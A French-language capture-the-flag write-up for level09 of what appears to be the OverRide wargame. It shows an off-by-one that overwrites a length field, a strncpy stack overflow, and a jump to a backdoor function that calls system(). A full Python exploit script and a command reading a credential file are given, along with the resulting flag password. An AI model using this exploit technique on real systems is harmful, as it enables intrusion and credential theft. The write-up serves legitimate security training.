### All I need is one byte

Nous avons un programme qui prend un username, puis un message, puis qui envoit le message, cool !

En regardant le code recompiler, on peut voir que le programme utilise un buffer commun pour toute ses operations.

```c
void handle_msg(void)
{
    char msg_buf[184];

    memset(&msg_buf[140], 0, 40);

    *(int *)&msg_buf[180] = 140;

    set_username(msg_buf);
    set_msg(msg_buf);

    puts(">: Msg sent!");
}
```

Il va ensuite manuellement dans les fonctions set, associer les 140 premiers bytes du buffer pour le message, les bytes 140-180 pour le username, et les bytes 180-184 pour la taille maximum du message.
Avec une layout comme ceci

```
[140 - input][40 - username][4 - max_len(du coup 140)]
```

La vulnerabilite n'est pas immediatement evidente, mais dans cette fonction

```c
void set_msg(char *msg_buf)
{
    char input_buffer[1024];
    memset(input_buffer, 0, sizeof(input_buffer));

    puts(">: Msg @Unix-Dude");
    printf(">>: ");
    fgets(input_buffer, 1024, stdin);

    int max_len = *(int *)&msg_buf[180];
    strncpy(msg_buf, input_buffer, (size_t)max_len);
}
```

On se rend compte que le strncpy utilise la taille dans max_len.
Fun fact, strncpy a recemment ete retirer du kernel linux car trop dangereuse, on peut dire que c'est deprecated !
Si nous arrivions a re ecrire par dessus la valeur de max len, nous pourrions gagner en puissance d'ecriture au dela du buffer grace a strncpy

Avec gdb, si on regarde, on voit la valeur qui est juste apres le buffer de username, si on remplis le buffer de A ca donne ca

![alt text](image-2.png)

Nous voyons bien apres tout les 41, puis le \n, puis la valeur du buffer initial de 140 (0x8c).
En regardant le code, on se rend compte qu'il y a une off by one error dans la boucle d'ecriture du buffer username

```c
void set_username(char *msg_buf)
{
    char input_buffer[140];
    memset(input_buffer, 0, sizeof(input_buffer));

    puts(">: Enter your username");
    printf(">>: ");
    fgets(input_buffer, 128, stdin);

    for (int i = 0; (i <= 40) && (input_buffer[i] != '\0'); i++) { //<= au lieu de < 40 !!
        msg_buf[140 + i] = input_buffer[i];
    }

    printf(">: Welcome, %s", &msg_buf[140]);
}
```

Nous avons donc en theorie 41 de puissance d'ecriture, dans GDB, essayons donc d'ecrire 41 characteres avec un X a la fin.

![alt text](image.png)

Nous avons pu re ecrire par dessus la valeur !! Nous pouvons donc en theorie ecrire avec 255 de puissance si nous pouvons passer 0xff en byte final de l'input d'username.

## How to attack

Nous avons deja pu remarquer que le binaire est en systeme 64 bits, ce qui a pour effet que gdb nous donne un offset pour l'addresse de ses instructions plutot qu'une addresse en dur.
Ca pourrait nous conpliquer la tache, mais le binaire possede une backdoor secrete ! Bien pratique

```c
void secret_backdoor(void)

{
  char local_88 [128];

  fgets(local_88,0x80,_stdin);
  system(local_88);
  return;
}
```

Pour avoir son addresse, il faura `info functions` dans gdb une fois le programme lancer.

On peut ensuite executer un petit script, qui va re ecrire par dessus la valeur de max len en premiere input, et avec un offset finder en deuxieme input afin de pouvoir voir ou ca pete.

```python
import sys

username_payload = "A" * 40 + "\xff" + "\n"

#0x000055555555488c
#Pour trouver cette addre, il faut break main, run, puis info functions, sinon la fonction est juste en mode offset.

hack_addr = "\x8c\x48\x55\x55\x55\x55\x00\x00"

msg_payload = "Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2Ad3Ad4Ad5Ad6Ad7Ad8Ad9Ae0Ae1Ae2Ae3Ae4Ae5Ae6Ae7Ae8Ae9Af0Af1Af2Af3Af4Af5Af6Af7Af8Af9Ag0Ag1Ag2Ag3Ag4Ag5Ag" + hack_addr + "\n"

sys.stdout.write(username_payload)
sys.stdout.flush()
sys.stdout.write(msg_payload)
sys.stdout.flush()
```

```bash
cat > /tmp/script.py
```

```bash
(python /tmp/script.py; cat) | ./level09
```

## Sometime lucky

Et euh ... Coup de chance ! L'offset etait exactement la valeur par default de `https://wiremask.eu/tools/buffer-overflow-pattern-generator/` - 200 !

Cela nous ouvre donc un prompt qui sera exec par system, on pourrait ouvrir un shell avec `bash` ou `/bin/sh`, mais autant direct avoir ce qu'on veut
    
```bash
cat /home/users/end/.pass
```

Ce qui nous donne le flag !

```
j4AunAPDXaJxxWjYEUxpanmvSgRDV3tpA5BEaBuE
```

Petit lap de victoire:

```bash
su end
Password:
end@OverRide:~$ ls
end
end@OverRide:~$ cat end
GG !
```
